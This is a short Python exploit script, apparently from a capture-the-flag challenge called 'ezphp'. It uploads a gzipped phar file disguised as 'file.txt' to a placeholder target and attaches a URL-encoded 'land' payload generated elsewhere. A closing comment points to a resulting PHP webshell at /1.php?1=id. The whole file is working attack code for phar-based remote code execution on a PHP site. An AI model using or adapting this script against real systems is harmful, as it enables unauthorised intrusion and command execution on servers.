#!/usr/bin/env python3
# ezphp：上传 gzip 后的 phar 并发送 land payload
import requests, sys

URL = "http://TARGET/"
PAY = sys.argv[1]          # exp.php 输出的 urlencode 后的串
FILE = "phpinfo.phar.gz"

s = requests.Session()
with open(FILE, "rb") as f:
    r = s.post(URL + "?land=" + PAY,
               files={"file": ("file.txt", f, "application/gzip")})
print(r.status_code, len(r.text))
# 之后访问 /uploads/<uploadName> 或 /1.php?1=id
